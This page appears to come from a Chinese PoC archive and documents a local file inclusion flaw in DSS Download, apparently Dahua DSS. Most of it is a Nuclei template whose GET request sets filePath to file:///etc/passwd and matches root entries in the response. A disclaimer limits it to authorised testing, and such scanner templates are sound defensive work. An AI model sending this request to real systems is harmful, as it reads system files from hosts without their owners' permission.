---
title: 'dss-download-fileread: DSS Download - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: DSS Download
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/dss-download-fileread.yaml
biupoc_url: https://poc.biu.life/ti/Z_ajvdA0XipomcCGppXhp7-zCHs_GHPRLvondXiSadhKto085P3nj-eQecpgf2EcRkqS60Q0RuYI-j02TjKFHaCMMK0v1tdh6CqU
references:
- https://s4e.io/tools/dss-download-local-file-inclusion
- https://github.com/emadshanab/goby-poc/blob/main/Dahua-DSS-System-Arbitrary-file-download-CNVD-2020-61986.json
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://github.com/0xmaximus/final_freaking_nuclei_templates
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://www.ddosi.org/one-fox-v5/
---

# dss-download-fileread: DSS Download - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Z_ajvdA0XipomcCGppXhp7-zCHs_GHPRLvondXiSadhKto085P3nj-eQecpgf2EcRkqS60Q0RuYI-j02TjKFHaCMMK0v1tdh6CqU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：DSS Download
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

DSS Download is vulnerable to local file inclusion.

## PoC

```yaml
id: dss-download-fileread

info:
  name: DSS Download - Local File Inclusion
  author: ritikchaddha
  severity: high
  description: DSS Download is vulnerable to local file inclusion.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: lfi,dss,lfr,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/portal/attachment_downloadByUrlAtt.action?filePath=file:///etc/passwd"

    host-redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:[x*]:0:0:"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022076cb7d53a7b7764746937fba00e752e267aafd45d3216507124a4374f587c80a02210093606f4a4a32135329865d6ff484051512a22bdddd0396c2458dc44601603494:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dss-download-fileread-dss-download-local-file-inclusion.yaml`](../../pocs/2025/2025_dss-download-fileread-dss-download-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/dss-download-fileread.yaml
- https://s4e.io/tools/dss-download-local-file-inclusion
- https://github.com/emadshanab/goby-poc/blob/main/Dahua-DSS-System-Arbitrary-file-download-CNVD-2020-61986.json
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://github.com/0xmaximus/final_freaking_nuclei_templates
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://www.ddosi.org/one-fox-v5/
